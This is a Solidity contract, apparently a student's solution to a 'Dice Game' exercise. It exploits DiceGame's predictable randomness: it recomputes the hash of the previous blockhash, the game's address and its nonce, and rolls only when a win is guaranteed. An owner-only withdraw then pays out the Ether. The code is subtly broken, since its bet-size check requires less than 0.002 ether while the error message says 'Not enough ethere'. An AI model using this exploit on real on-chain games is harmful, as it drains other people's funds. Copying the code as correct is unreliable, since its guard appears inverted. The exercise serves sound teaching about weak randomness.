pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address payable to) external onlyOwner{
        (bool sent,)=to.call{value:address(this).balance}("");
        require(sent,"Failed");
    }

    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() public payable{
        require(msg.value<0.002 ether,"Not enough ethere");
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("This is the rigged contract",roll);
        if(roll<=5){
            diceGame.rollTheDice{value:msg.value}();
        }
        else{
            revert("Not a win");
        }
    }
    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable{}
}
